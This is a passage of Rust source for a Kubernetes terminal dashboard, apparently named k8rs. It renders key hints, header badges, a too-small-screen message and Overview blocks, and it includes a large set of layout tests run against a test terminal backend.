    let bar = Scrollbar::new(ScrollbarOrientation::VerticalRight).style(t.border);
    frame.render_stateful_widget(bar, area.inner(Margin::new(0, 1)), &mut state);
}

fn draw_placeholder(frame: &mut Frame, area: Rect, app: &App, t: &Theme) {
    let block = titled_block(title(app.tab), t);
    let inner = block.inner(area);
    frame.render_widget(block, area);
    let text = if app.login_wait {
        LOGIN_WAIT
    } else {
        "This tab fills in once k8rs connects to the cluster."
    };
    let text = Paragraph::new(text)
        .style(t.muted)
        .alignment(Alignment::Center)
        .wrap(Wrap { trim: true });
    frame.render_widget(text, inner.centered_vertically(Constraint::Length(2)));
}

fn height(lines: &[Line]) -> u16 {
    u16::try_from(lines.len()).unwrap_or(u16::MAX)
}

fn draw_command(frame: &mut Frame, area: Rect, cmd: &ShellCommand, t: &Theme) {
    if cmd.as_ref().is_empty() {
        return;
    }
    let area = inset(area);
    let line = Line::from(vec![
        Span::styled("$ ", t.muted),
        Span::styled(cmd.as_ref(), t.text),
    ]);
    frame.render_widget(&line, area);
    if line.width() + 1 + PARITY.len() <= usize::from(area.width) {
        frame.render_widget(
            Line::from(Span::styled(PARITY, t.muted)).right_aligned(),
            area,
        );
    }
}

const SHELL_HINT: &str = "e shell";
const FORWARD_HINT: &str = "w forward";
const RESTART_HINT: &str = "t restart";
const SCALE_HINT: &str = "s scale";
const EDIT_HINT: &str = "m edit";
const UNDO_HINT: &str = "u go back";
const CORDON_HINT: &str = "o cordon";
const UNCORDON_HINT: &str = "o uncordon";
const SUSPEND_HINT: &str = "z suspend";
const RESUME_HINT: &str = "z resume";
const RUN_HINT: &str = "h run now";
const DRAIN_HINT: &str = "i drain";
const APPROVE_HINT: &str = "a approve";
const MOVE_HINT: &str = "j/k move";
const DETAIL_HINT: &str = "⏎ detail";
const NAMESPACE_HINT: &str = "n namespace";
const BACK_HINT: &str = "esc back";
const CLEAR_HINT: &str = "esc clear";
const PODS_HINT: &str = "P pods";

// The write keys of the row, after its read keys.
fn write_hints(app: &App) -> impl Iterator<Item = &'static str> {
    let restart = offers_restart(app).then_some(RESTART_HINT);
    let cordon = offers_cordon(app).map(|cordon| if cordon { CORDON_HINT } else { UNCORDON_HINT });
    let suspend =
        offers_suspend(app).map(|suspend| if suspend { SUSPEND_HINT } else { RESUME_HINT });
    let shell = offers_shell(app).then_some(SHELL_HINT);
    shell
        .into_iter()
        .chain(restart)
        .chain(offers_scale(app).then_some(SCALE_HINT))
        .chain(offers_undo(app).then_some(UNDO_HINT))
        .chain(restart.and(Some(EDIT_HINT)))
        .chain(cordon)
        .chain(offers_drain(app).then_some(DRAIN_HINT))
        .chain(offers_forward(app).then_some(FORWARD_HINT))
        .chain(suspend)
        .chain(offers_run_now(app).then_some(RUN_HINT))
}

fn hints(app: &App) -> Vec<&'static str> {
    if let Some(c) = app.confirm.as_ref().filter(|_| !app.help) {
        return confirm::hints(c);
    }
    if app.forward_stop.is_some() && !app.help {
        return forward::stop_hints();
    }
    if let Some(input) = app.scale.as_ref().filter(|_| !app.help) {
        return scale::hints(input);
    }
    if app.jump.is_some() {
        return jump::hints();
    }
    if app.shell_pick.is_some() && !app.help {
        return PICKER_HINTS.to_vec();
    }
    if let Some(add) = &app.add_file {
        return add_file::hints(add);
    }
    match (&app.name_prompt, &app.contexts) {
        (Some(p), _) => return guard::hints(p),
        (None, Some(p)) if !app.help => return contexts::hints(app, p),
        _ => {}
    }
    let own = app.tab == Tab::Resources
        && app.overview.is_some()
        && !(app.help || app.typing || app.picker.is_some());
    let mut hints = if own {
        resources::hints(app)
    } else {
        tab_hints(app).to_vec()
    };
    hints.retain(|h| *h != PODS_HINT || offers_pods_of(app));
    if let Some(at) = hints.iter().position(|h| *h == DETAIL_HINT) {
        hints.splice(at + 1..at + 1, write_hints(app));
    }
    if app.pods_of.is_some()
        && let Some(at) = hints.iter().position(|h| *h == NAMESPACE_HINT)
    {
        hints[at] = back_hint(app);
    }
    if let Some(at) = hints.iter().position(|h| *h == MOVE_HINT)
        && offers_approve(app)
    {
        hints.insert(at + 1, APPROVE_HINT);
    }
    // First, so a narrow line does not drop it.
    if has_unreadable(app) && on_table(app) && !hints.contains(&RETRY_HINT) {
        hints.insert(0, RETRY_HINT);
    }
    hints
}

// What `Esc` does over the pods of an object.
fn back_hint(app: &App) -> &'static str {
    if pod_filter(app).is_empty() {
        BACK_HINT
    } else {
        CLEAR_HINT
    }
}

// No popup, view, picker or prompt is open, so the keys are the tab's own.
fn on_table(app: &App) -> bool {
    !(app.help
        || app.detail
        || app.typing
        || app.picker.is_some()
        || app.shell_pick.is_some()
        || app.contexts.is_some()
        || app.drain.open.is_some())
}

const POD_HINTS: [&str; 10] = [
    "l logs",
    "d describe",
    "y YAML",
    DETAIL_HINT,
    "/ filter",
    NAMESPACE_HINT,
    MOVE_HINT,
    "b sort",
    "? help",
    "q quit",
];

// A Job, an HPA or a workload whose pods are refused has nothing that `l`, `d` or `y` opens here.
fn problem_hints(app: &App) -> &'static [&'static str] {
    const ALL: &[&str] = &[
        "l logs",
        "d describe",
        "y YAML",
        DETAIL_HINT,
        "j/k move",
        "? help",
        "q quit",
    ];
    match selected_subject(app) {
        Some(Subject::Pod { .. }) => ALL,
        Some(_) => &ALL[1..],
        None => &ALL[3..],
    }
}

fn tab_hints(app: &App) -> &'static [&'static str] {
    match app.tab {
        _ if app.help => &["? close help", "q quit"],
        _ if app.overview.is_none() && app.failure.is_some() => {
            &["r retry now", "? help", "q quit"]
        }
        _ if app.overview.is_none() => &["? help", "q quit"],
        Tab::Nodes | Tab::Pods | Tab::Resources if app.typing => {
            &["type to filter", "⏎ keep filter", "esc clear", "↑↓ move"]
        }
        Tab::Pods | Tab::Resources if app.picker.is_some() => {
            &["j/k move", "⏎ pick", "esc close", "q quit"]
        }
        Tab::Nodes | Tab::Pods | Tab::Problems if app.detail => &["esc close", "? help", "q quit"],
        Tab::Nodes if denied_nodes(app).is_some() => &[RETRY_HINT, "1-6 tabs", "? help", "q quit"],
        Tab::Nodes if unread_nodes(app).is_some() => &["1-6 tabs", "? help", "q quit"],
        Tab::Nodes if table_len(app) == 0 => &["/ filter", "? help", "q quit"],
        Tab::Pods if table_len(app) == 0 => &["/ filter", NAMESPACE_HINT, "? help", "q quit"],
        Tab::Nodes => &[
            "d describe",
            "y YAML",
            DETAIL_HINT,
            MOVE_HINT,
            "/ filter",
            PODS_HINT,
            "? help",
            "q quit",
        ],
        Tab::Problems if !app.problems.findings.is_empty() => problem_hints(app),
        Tab::Pods => &POD_HINTS,
        Tab::Analysis => analysis::hints(app),
        _ => &["1-6 tabs", "? help", "q quit"],
    }
}

const RETRY_HINT: &str = "r try again";
const KEY_LINE_TAIL: [&str; 3] = ["? help", "? close help", "q quit"];

// A line that is too wide gives up `P pods` first, then the group hint (docs/screens.md), then hints
// from the right.
fn fit_hints(hints: &[&str], width: usize, sep: &str) -> String {
    let older: Vec<&str> = hints.iter().copied().filter(|h| *h != PODS_HINT).collect();
    let whole = [hints.join(sep), older.join(sep)];
    if let Some(line) = whole.into_iter().find(|l| l.chars().count() <= width) {
        return line;
    }
    let hints: Vec<&str> = hints
        .iter()
        .copied()
        .filter(|h| *h != resources::GROUP_HINT)
        .collect();
    let tail_at = hints
        .iter()
        .rposition(|h| !KEY_LINE_TAIL.contains(h))
        .map_or(0, |i| i + 1);
    let (body, tail) = hints.split_at(tail_at);
    let joined = |keep: usize| [&body[..keep], tail].concat().join(sep);
    (1..=body.len())
        .rev()
        .map(joined)
        .find(|line| line.chars().count() <= width)
        .unwrap_or_else(|| tail.join(sep))
}

fn draw_keys(frame: &mut Frame, area: Rect, hints: &[&str], t: &Theme) {
    let sep = if area.width >= WIDE { "   " } else { "  " };
    let room = usize::from(inset(area).width).saturating_sub(1);
    let text = format!(" {}", fit_hints(hints, room, sep));
    frame.render_widget(Line::styled(text, t.muted), inset(area));
}

// --- START FEATURE: too-small-screen ---
// Below 80×24 the frame would break, so only this message is drawn; it redraws on resize.
fn too_small(frame: &mut Frame, area: Rect, app: &App) {
    let t = &app.theme;
    let quit = if q_quits(app) { "q" } else { "Ctrl+C" };
    let lines = vec![
        Line::styled("Terminal too small", t.warn),
        Line::default(),
        Line::styled(
            format!("k8rs needs at least {MIN_WIDTH} × {MIN_HEIGHT}"),
            t.text,
        ),
        Line::styled(format!("now: {} × {}", area.width, area.height), t.muted),
        Line::default(),
        Line::styled("make the window bigger, or", t.muted),
        Line::from(vec![
            Span::styled(quit, t.accent),
            Span::styled("  quit", t.muted),
        ]),
    ];
    let height = height(&lines);
    let text = Paragraph::new(lines).alignment(Alignment::Center);
    frame.render_widget(text, area.centered_vertically(Constraint::Length(height)));
}
// --- END FEATURE: too-small-screen ---

#[cfg(test)]
mod tests {
    use super::*;
    use crate::app::refresh_reports;
    use crate::certs::{CertInfo, CertKind, KubeCert};
    use crate::k8s::Clashes;
    use crate::k8s::Overview;
    use crate::k8s::{ApiFailure, Counts, Failure, Fallback, Health, NodeRow, PodGroups, PodRow};
    use crate::k8s::{KindUpdate, ReportUpdate};
    use crate::theme::{Flavour, theme};
    use k8s_openapi::api::certificates::v1::CertificateSigningRequest;
    use k8s_openapi::api::core::v1::Pod;
    use k8s_openapi::api::policy::v1::PodDisruptionBudget;
    use k8s_openapi::jiff::Timestamp;
    use k8s_openapi::serde_json::{from_value, json};
    use kube::api::DynamicObject;
    use ratatui::{Terminal, backend::TestBackend};

    mod limited_rights;
    mod normal_states;

    fn screen(width: u16, height: u16, app: &App) -> Vec<String> {
        let mut terminal = Terminal::new(TestBackend::new(width, height)).unwrap();
        terminal.draw(|f| draw(f, app)).unwrap();
        let buf = terminal.backend().buffer();
        (0..height)
            .map(|y| (0..width).map(|x| buf[(x, y)].symbol()).collect())
            .collect()
    }

    fn blank() -> App {
        App::new(
            theme(Flavour::Mocha, true),
            "kind-k8rs".into(),
            "https://127.0.0.1:34263".into(),
        )
    }

    #[test]
    fn draws_the_frame_rows_at_the_minimum_size() {
        let rows = screen(80, 24, &blank());
        assert!(rows[0].starts_with(" ⬢ k8rs │"));
        assert!(rows[0].ends_with("◌ loading "));
        assert!(rows[1].starts_with("  1 Overview   2 Nodes   3 Pods"));
        assert!(rows[2].chars().all(|c| c == '─'));
        assert!(rows[3].starts_with("╭─ Overview ─"));
        assert!(rows[21].chars().all(|c| c == '─'));
        assert_eq!(
            rows[22].split("  ").next().unwrap(),
            " $ kubectl cluster-info"
        );
        assert_eq!(rows[23].trim_end(), "  ? help  q quit");
    }

    fn connected() -> App {
        let mut app = blank();
        app.overview = Some(Overview {
            context: "kind-k8rs".into(),
            server: "https://127.0.0.1:34263".into(),
            k8s_version: "v1.37.0".into(),
            counts: Default::default(),
            namespaces: Ok(vec![]),
            created: None,
            certs: vec![],
        });
        app
    }

    #[test]
    fn the_header_state_follows_the_resources_kind() {
        let mut app = connected();
        app.tab = Tab::Resources;
        let label = |app: &App| screen(80, 24, app)[0].trim_end().to_owned();
        assert!(label(&app).ends_with("◌ loading"));
        app.resources.listed = true;
        assert!(label(&app).ends_with("● connected"));
        let mut with = |kind| {
            app.resources.error = Some(Failure {
                kind,
                text: "x".into(),
            });
            label(&app)
        };
        assert!(with(ApiFailure::LoginExpired).ends_with("× login expired"));
        assert!(with(ApiFailure::Unreachable).ends_with("× error"));
        assert!(with(ApiFailure::Denied).ends_with("● connected"));
        assert!(with(ApiFailure::NotFound).ends_with("● connected"));
        app.tab = Tab::Nodes;
        app.resources.error = None;
        app.resources.listed = false;
        assert!(
            label(&app).ends_with("● connected"),
            "only the Resources tab"
        );
    }

    #[test]
    fn a_failing_node_watch_still_shows_on_the_resources_tab() {
        let mut app = connected();
        app.tab = Tab::Resources;
        app.nodes_error = Some(Failure {
            kind: ApiFailure::Unreachable,
            text: "x".into(),
        });
        assert!(
            screen(80, 24, &app)[0]
                .trim_end()
                .ends_with("◌ reconnecting")
        );
    }

    #[test]
    fn header_shows_the_cluster_at_both_widths() {
        let wide = screen(120, 36, &connected());
        assert!(
            wide[0].starts_with(" ⬢ k8rs │ cluster https://127.0.0.1:34263  kubernetes v1.37.0 ")
        );
        assert!(wide[0].ends_with("   kind-k8rs   ● connected "));
        let narrow = screen(80, 24, &connected());
        assert!(narrow[0].starts_with(" ⬢ k8rs │ v1.37.0 "));
        assert!(narrow[0].ends_with("   kind-k8rs   ● connected "));
        for row in [&wide[0], &narrow[0]] {
            assert_eq!(row.matches("kind-k8rs").count(), 1, "{row}");
        }
    }

    #[test]
    fn the_name_of_the_context_is_a_label_in_the_style_of_the_selected_tab() {
        let mut terminal = Terminal::new(TestBackend::new(80, 24)).unwrap();
        let app = connected();
        terminal.draw(|frame| draw(frame, &app)).unwrap();
        let buffer = terminal.backend().buffer();
        let marked = |x: &u16| {
            let style = buffer[(*x, 0)].style();
            style.fg == app.theme.tab_selected.fg
                && style.add_modifier == app.theme.tab_selected.add_modifier
        };
        let label: String = (0..80)
            .filter(marked)
            .map(|x| buffer[(x, 0)].symbol())
            .collect();
        assert_eq!(label, " kind-k8rs ");
    }

    #[test]
    fn a_switch_names_the_new_context_at_once_while_it_loads_and_when_it_fails() {
        for (width, height) in [(120, 36), (80, 24)] {
            let mut app = connected();
            crate::app::reset_for_context(&mut app, "prod-eu".into());
            app.loading = true;
            let row = &screen(width, height, &app)[0];
            assert!(row.ends_with("   prod-eu   ◌ loading "), "{row}");
            assert!(!row.contains("kind-k8rs"), "{row}");
            assert!(!row.contains("cluster"), "no address yet: {row}");
            app.loading = false;
            app.failure = Some(Failure {
                kind: ApiFailure::Unreachable,
                text: "x".into(),
            });
            let row = &screen(width, height, &app)[0];
            assert!(row.ends_with("   prod-eu   × unreachable "), "{row}");
        }
    }

    #[test]
    fn a_long_name_of_wide_letters_never_pushes_the_state_off_the_row() {
        let mut app = connected();
        (app.name_clash, app.read_only) = (true, true);
        for name in ["界".repeat(200), "x".repeat(200)] {
            app.overview.as_mut().unwrap().context = name;
            for (width, height) in [(120, 36), (80, 24)] {
                let row = &screen(width, height, &app)[0];
                assert!(row.contains('…'), "{row}");
                assert!(
                    row.ends_with("…  name clash · read-only   ● connected "),
                    "{row}"
                );
            }
        }
    }

    #[test]
    fn a_context_without_a_name_draws_no_label() {
        let mut app = connected();
        app.overview.as_mut().unwrap().context = String::new();
        let row = &screen(80, 24, &app)[0];
        let blank = " ".repeat(80 - 1 - 16 - 12);
        assert_eq!(*row, format!(" ⬢ k8rs │ v1.37.0{blank}● connected "));
    }

    #[test]
    fn read_only_stands_left_of_the_state_at_both_widths() {
        for (width, height) in [(120, 36), (80, 24)] {
            let mut app = connected();
            assert!(!screen(width, height, &app)[0].contains("read-only"));
            app.read_only = true;
            assert!(screen(width, height, &app)[0].ends_with("  read-only   ● connected "));
        }
        let mut app = blank();
        app.read_only = true;
        assert!(screen(80, 24, &app)[0].ends_with("  read-only   ◌ loading "));
    }

    #[test]
    fn a_name_clash_stands_left_of_read_only_and_the_state() {
        for (width, height) in [(120, 36), (80, 24)] {
            let mut app = connected();
            app.name_clash = true;
            let row = &screen(width, height, &app)[0];
            assert!(row.ends_with("  name clash   ● connected "), "{row}");
            app.read_only = true;
            let row = &screen(width, height, &app)[0];
            assert!(
                row.ends_with("  name clash · read-only   ● connected "),
                "{row}"
            );
        }
    }

    #[test]
    fn the_longest_badge_leaves_the_namespace_on_screen_at_80_columns() {
        let mut app = connected();
        app.name_clash = true;
        app.read_only = true;
        app.scope = Some("lab".into());
        app.overview.as_mut().unwrap().context = "prod-eu-west-1-payments".into();
        let row = &screen(80, 24, &app)[0];
        assert!(row.contains("   prod-eu-west…  name clash"), "{row}");
        assert!(row.contains("│ v1.37.0  ns lab "), "{row}");
        app.fallback = Some(crate::k8s::Fallback {
            namespace: "lab".into(),
            reason: "denied".into(),
        });
        let row = &screen(80, 24, &app)[0];
        assert!(row.contains("│ scope: ns lab "), "{row}");
        assert!(
            row.ends_with("  name clash · read-only   ● connected "),
            "{row}"
        );
    }

    fn protected() -> App {
        let mut app = connected();
        app.raw_context = "prod-eu".into();
        app.marks = crate::marks::Marks::of(&["prod-eu"]);
        app.overview.as_mut().unwrap().context = "prod-eu".into();
        app
    }

    #[test]
    fn a_protected_context_says_what_stands_in_the_way_of_a_write() {
        for (clash, read_only, writes_on, words) in [
            (false, false, false, "PROTECTED · writes off"),
            (false, false, true, "PROTECTED · writes ON"),
            (false, true, false, "PROTECTED · read-only"),
            (true, false, false, "PROTECTED · name clash"),
            (true, true, false, "PROTECTED · name clash · read-only"),
        ] {
            let mut app = protected();
            (app.name_clash, app.read_only, app.writes_on) = (clash, read_only, writes_on);
            for (width, height) in [(120, 36), (80, 24)] {
                let row = &screen(width, height, &app)[0];
                assert!(row.ends_with(&format!("  {words}   ● connected ")), "{row}");
                assert!(row.contains("prod-eu") && row.contains("v1.37.0"), "{row}");
            }
        }
    }

    #[test]
    fn the_whole_header_row_of_a_protected_context_is_red_and_only_that_row() {
        let row_style = |app: &App, y: u16| {
            let mut terminal = Terminal::new(TestBackend::new(80, 24)).unwrap();
            terminal.draw(|frame| draw(frame, app)).unwrap();
            let buffer = terminal.backend().buffer().clone();
            (0..80)
                .map(|x| buffer[(x, y)].style())
                .collect::<Vec<Style>>()
        };
        let mut app = protected();
        let red = |style: &Style| {
            style.fg == app.theme.protected.fg
                && style
                    .add_modifier
                    .contains(app.theme.protected.add_modifier)
        };
        assert!(row_style(&app, 0).iter().all(red));
        assert!(!row_style(&app, 1).iter().any(red));
        app.raw_context = "dev".into();
        let theme = app.theme;
        let red = |style: &Style| style.fg == theme.protected.fg;
        assert!(!row_style(&app, 0).iter().any(red));
    }

    #[test]
    fn the_longest_words_cut_the_header_cleanly_at_80_columns() {
        let mut app = protected();
        (app.name_clash, app.read_only) = (true, true);
        app.overview.as_mut().unwrap().context = "prod-eu-west-1-payments".into();
        let row = &screen(80, 24, &app)[0];
        assert!(row.contains("│   prod-eu-west-1-p…  PROTECTED ·"), "{row}");
        app.scope = Some("lab".into());
        let row = &screen(80, 24, &app)[0];
        assert!(row.contains("│ ns lab   prod-eu-w…  PROTECTED ·"), "{row}");
        app.scope = Some("n".repeat(40));
        let row = &screen(80, 24, &app)[0];
        assert!(row.contains("│ ns nnn…   prod-eu-…  PROTECTED ·"), "{row}");
        assert!(
            row.ends_with("name clash · read-only   ● connected "),
            "{row}"
        );
    }

    #[test]
    fn a_tight_header_marks_every_cut_of_the_namespace_also_beside_a_short_context() {
        let mut app = protected();
        (app.name_clash, app.read_only) = (true, true);
        app.scope = Some("lab".into());
        app.fallback = Some(crate::k8s::Fallback {
            namespace: "lab".into(),
            reason: "denied".into(),
        });
        for (name, left) in [
            ("dev", "│ scope: ns lab   dev  PROTECTED ·"),
            ("prod-eu", "│ scope: ns l…   pro…  PROTECTED ·"),
        ] {
            app.overview.as_mut().unwrap().context = name.into();
            let row = &screen(80, 24, &app)[0];
            assert!(row.contains(left), "{row}");
        }
    }

    #[test]
    fn a_full_header_drops_the_address_then_cuts_the_context_and_keeps_the_right_side() {
        let mut app = connected();
        app.read_only = true;
        let o = app.overview.as_mut().unwrap();
        o.server = format!("https://{}.example.com:6443", "a".repeat(60));
        let row = &screen(120, 36, &app)[0];
        assert!(row.starts_with(" ⬢ k8rs │ kubernetes v1.37.0  "));
        assert!(row.ends_with("   kind-k8rs   read-only   ● connected "));

        app.overview.as_mut().unwrap().context = format!("arn-{}", "b".repeat(200));
        for (width, height) in [(120, 36), (80, 24)] {
            let row = &screen(width, height, &app)[0];
            assert!(
                row.contains("v1.37.0   arn-bb") && row.contains("bb…  read-only   ● connected"),
                "{row}"
            );
        }
    }

    #[test]
    fn a_long_namespace_is_cut_before_the_context_disappears() {
        let mut app = connected();
        app.read_only = true;
        app.scope = Some("n".repeat(40));
        let o = app.overview.as_mut().unwrap();
        o.context = "prod-eu".into();
        o.k8s_version = "v1.30.4-eks-a737599".into();
        let row = &screen(80, 24, &app)[0];
        assert!(row.contains("│ v1.30.4-eks-a737599  ns nn"), "{row}");
        assert!(
            row.contains("n…   prod-eu  read-only   ● connected "),
            "{row}"
        );
        app.overview.as_mut().unwrap().context = "prod-eu-west-1-payments".into();
        assert!(screen(80, 24, &app)[0].contains("  ns nnnn…   prod-eu-wes…  read-only"));
    }

    #[test]
    fn format_age_matches_kubectl_human_duration() {
        let at = |s: i64| Timestamp::from_second(s).unwrap();
        let age = |s: i64| format_age(at(0), at(s));
        let (m, h, d) = (60, 3600, 86_400);
        let cases = [
            (-2, "<invalid>"),
            (-1, "0s"),
            (0, "0s"),
            (90, "90s"),
            (119, "119s"),
            (2 * m, "2m"),
            (5 * m + 30, "5m30s"),
            (10 * m - 1, "9m59s"),
            (10 * m, "10m"),
            (125 * m, "125m"),
            (3 * h - 1, "179m"),
            (3 * h, "3h"),
            (8 * h - 1, "7h59m"),
            (8 * h, "8h"),
            (48 * h - 1, "47h"),
            (2 * d, "2d"),
            (2 * d + 3 * h, "2d3h"),
            (8 * d - 1, "7d23h"),
            (8 * d, "8d"),
            (730 * d - 1, "729d"),
            (730 * d, "2y"),
            (731 * d, "2y1d"),
            (2920 * d, "8y"),
        ];
        for (secs, want) in cases {
            assert_eq!(age(secs), want, "{secs}s");
        }
    }

    #[test]
    fn fit_text_cuts_with_an_ellipsis() {
        assert_eq!(fit_text("kind-k8rs", 9), "kind-k8rs");
        assert_eq!(fit_text("kind-k8rs", 5), "kind…");
        assert_eq!(fit_text("abc", 0), "…");
    }

    fn day(d: i64) -> Timestamp {
        Timestamp::from_second(d * 86_400).unwrap()
    }

    // The seeded kind cluster of docs/screens.md, observed on its creation day.
    fn seeded() -> App {
        let mut app = connected();
        let o = app.overview.as_mut().unwrap();
        o.counts = Counts {
            nodes_ready: 1,
            nodes_total: 1,
            pods: PodGroups {
                running: 11,
                pending: 1,
                failing: 1,
                completed: 1,
                unknown: 0,
            },
        };
        o.namespaces = Ok((0..7).map(|i| format!("ns-{i}")).collect());
        o.created = Some(day(20_800));
        let cert = |kind, age: i64, left: i64| KubeCert {
            kind,
            info: Ok(CertInfo {
                not_before: day(20_800 - age),
                not_after: day(20_800 + left),
            }),
        };
        o.certs = vec![
            cert(CertKind::ClusterCa, 0, 3650),
            cert(CertKind::Client, 3285, 365),
        ];
        app.now = day(20_800);
        app
    }

    fn attention_app() -> App {
        let mut app = seeded();
        app.pods_listed = true;
        app.pods = (0..11)
            .map(|i| kind_pod("demo", &format!("web-{i}"), "Running", Health::Fine))
            .collect();
        app.problems.findings = sample_findings();
        app
    }

    #[test]
    fn needs_attention_shows_the_problems_rows_at_both_widths() {
        let all = screen(120, 36, &attention_app()).join("\n");
        assert!(all.contains("Needs attention · 2 "));
        assert!(all.contains("× demo/api     CrashLoopBackOff · it crashed (exit code 1)"));
        assert!(all.contains("◷ shop/worker  Pending · no node can accept it: Insufficient cpu"));
        assert!(all.contains("The 11 other pods are running. 4 Problems lists everything."));
        let narrow = screen(80, 24, &attention_app()).join("\n");
        assert!(narrow.contains("Needs attention · 2 · the other 11 pods are running"));
        assert!(narrow.contains("× demo/api     CrashLoopBackOff · it crashed (exit code 1); Kub"));
        assert!(
            narrow.contains("◷ shop/worker  Pending · no node can accept it: Insufficient cpu")
        );
    }

    #[test]
    fn needs_attention_waits_for_the_pod_list_then_says_nothing_is_wrong() {
        let mut app = attention_app();
        app.problems.findings.clear();
        app.pods_listed = false;
        assert!(screen(120, 36, &app).join("\n").contains("Reading pods…"));
        app.pods_listed = true;
        let all = screen(120, 36, &app).join("\n");
        assert!(all.contains("✓ Nothing needs attention · 11 pods running"));
    }

    #[test]
    fn findings_show_before_the_pod_list_arrives_and_a_flagged_pod_is_not_counted_running() {
        let mut app = attention_app();
        app.pods_listed = false;
        let name = app.problems.findings[0].name.clone();
        let all = screen(120, 36, &app).join("\n");
        assert!(all.contains(&name) && !all.contains("Reading pods…"));
        let mut problems = on_problems();
        problems.pods_listed = false;
        let all = screen(120, 36, &problems).join("\n");
        assert!(all.contains(&name) && !all.contains("Reading pods and nodes…"));

        let mut flagged = sample_findings().remove(0);
        (flagged.namespace, flagged.name) = (Some("demo".into()), "web".into());
        let mut counted = attention_app();
        counted.pods = vec![
            kind_pod("demo", "web", "Running", Health::Fine),
            kind_pod("demo", "db", "Running", Health::Fine),
        ];
        counted.problems.findings = vec![flagged];
        assert_eq!(crate::app::running_pods(&counted), 1);
    }

    #[test]
    fn needs_attention_says_how_many_more_when_the_rows_run_out() {
        let mut app = attention_app();
        app.problems.findings = (0..30)
            .map(|i| {
                let mut f = sample_findings().remove(0);
                f.name = format!("p{i:02}");
                f
            })
            .collect();
        let all = screen(80, 24, &app).join("\n");
        assert!(
            all.contains(" more · 4 Problems lists everything."),
            "{all}"
        );
    }

    #[test]
    fn overview_draws_the_mockup_blocks_at_120_columns() {
        let rows = screen(120, 36, &seeded());
        let row = |n: usize| rows[n].trim_end();
        assert!(row(3).starts_with(" ╭─ Cluster ─"));
        assert!(row(3).contains("╮  ╭─ Pods by phase · 14 total ─"));
        assert!(row(5).starts_with(" │  Context       kind-k8rs "));
        assert!(row(5).contains("│  Running    ▇▇▇▇▇▇▇▇▇▇▇▇▇▇▇▇▇▇▇▇▇▇▇▇▇▇▇▇▇▇▇▇▇▇ 11 "));
        assert!(row(6).starts_with(" │  API server    https://127.0.0.1:34263 "));
        assert!(row(8).starts_with(" │  Created       2026-12-13  (today) "));
        assert!(row(9).starts_with(" │  Namespaces    7 "));
        assert!(row(6).contains("│  Pending    ▇▇▇ 1 "));
        assert!(row(11).starts_with(" │  Nodes ready   ████████████████████████  1 / 1  100% "));
        assert!(row(13).starts_with(" │  Cluster CA          3650 days left · 2036-12-10  "));
        assert!(row(14).starts_with(" │  Client certificate   365 days left · 2027-12-13  "));
        assert!(row(17).starts_with(" ╰─") && row(17).ends_with("─╯"));
        assert!(row(11).contains("╭─ How full ─"));
        assert!(row(13).contains("│  Reading nodes and pods…"));
        assert!(row(19).starts_with(" ╭─ Needs attention"));
    }

    #[test]
    fn overview_at_120x24_still_draws_needs_attention() {
        let all = screen(120, 24, &attention_app()).join("\n");
        assert!(all.contains("Needs attention"), "{all}");
        let target = sample_findings().remove(0).name;
        assert!(all.contains(&target), "{all}");
    }

    #[test]
    fn overview_draws_the_mockup_blocks_at_80_columns() {
        let rows = screen(80, 24, &seeded());
        let row = |n: usize| rows[n].trim_end();
        assert!(row(3).starts_with("╭─ Cluster ─"));
        assert!(row(3).contains("╮  ╭─ Pods · 14 ─"));
        assert!(row(4).starts_with("│ Context     kind-k8rs "));
        assert!(row(4).contains("│ Running    ▇▇▇▇"));
        assert!(row(5).starts_with("│ API         https://127.0.0.1:34263 │"));
        assert!(row(7).starts_with("│ Created     2026-12-13 (today) "));
        assert!(row(9).starts_with("│ Nodes ready ██████████ 1/1 "));
        assert!(row(11).starts_with("│ Cluster CA  3650 days left  "));
        assert!(row(12).starts_with("│ Client cert  365 days left  "));
        assert!(row(9).contains("╭─ How full ─"));
        assert_eq!(
            row(13),
            "╰─────────────────────────────────────╯  ╰─────────────────────────────────────╯"
        );
        assert!(row(14).starts_with("╭─ Needs attention"));
    }

    #[test]
    fn overview_shows_unknowns_and_errors_inside_their_blocks() {
        let mut app = seeded();
        let o = app.overview.as_mut().unwrap();
        o.created = None;
        o.namespaces = Err(ApiFailure::Other("x".repeat(200)));
        o.certs[1].info = Err(format!("not an X.509 certificate {}", "y".repeat(200)));
        let rows = screen(80, 24, &app);
        let row = |n: usize| rows[n].trim_end();
        assert!(row(7).starts_with("│ Created     unknown "));
        assert!(row(8).starts_with("│ Namespaces  could not be read "));
        assert!(row(12).starts_with("│ Client cert not an X.509 certifica"));
        assert!(row(12).contains("… │  │"), "{}", row(12));
        app.overview.as_mut().unwrap().certs.clear();
        let rows = screen(80, 24, &app);
        assert!(rows[11].starts_with("│ Certificates  none in kubeconfig  "));
        let wide = screen(120, 36, &app).join("\n");
        assert!(wide.contains("│  Certificates  none in this kubeconfig  "));
    }

    // `n0` has room, `n1` is almost out of CPU.
    fn overview_with_room() -> App {
        let mut app = on_capacity();
        press(&mut app, '1');
        refresh_reports(&mut app);
        app
    }

    #[test]
    fn how_full_adds_up_the_nodes_and_names_the_fullest_one() {
        let mut app = overview_with_room();
        assert_eq!(app.capacity.len(), 2);
        let wide = screen(120, 36, &app).join("\n");
        assert!(
            wide.contains("─ How full · fullest node: n1, CPU 9"),
            "{wide}"
        );
        let narrow = screen(80, 24, &app).join("\n");
        assert!(narrow.contains("─ How full · n1: CPU 9"), "{narrow}");
        let n0 = app.node_objs[0].clone();
        crate::app::apply_nodes(&mut app, KindUpdate::Deleted(n0));
        refresh_reports(&mut app);
        let one = "─ How full · reserved by pods ─";
        both_show(
            &app,
            &[one, "$ kubectl cluster-info && kubectl describe nodes"],
        );
    }

    #[test]
    fn how_full_shows_no_part_of_a_sum_and_says_when_it_is_old() {
        let mut app = overview_with_room();
        app.pods_error = Some(broken(ApiFailure::Unreachable, "refused"));
        both_show(&app, &["─ How full · out of date ─"]);
        let denied = [
            "Cannot be added up: 403 Forbidden",
            "list + watch pods in all namespaces",
        ];
        app.pods_error = Some(broken(ApiFailure::Denied, "forbidden"));
        both_show(&app, &denied);
        app.pods_error = None;
        app.fallback = Some(crate::k8s::Fallback {
            namespace: "shop".into(),
            reason: "denied".into(),
        });
        both_show(&app, &denied);
        app.fallback = None;
        app.pods_listed = false;
        both_show(&app, &["─ How full ─", "Reading nodes and pods…"]);
        app.pods_error = Some(broken(ApiFailure::Unreachable, "refused"));
        both_show(&app, &["The pods could not be read.", "refused"]);
    }

    #[test]
    fn pods_of_an_unknown_phase_keep_every_row_of_both_blocks() {
        let mut app = overview_with_room();
        app.overview.as_mut().unwrap().counts.pods.unknown = 1;
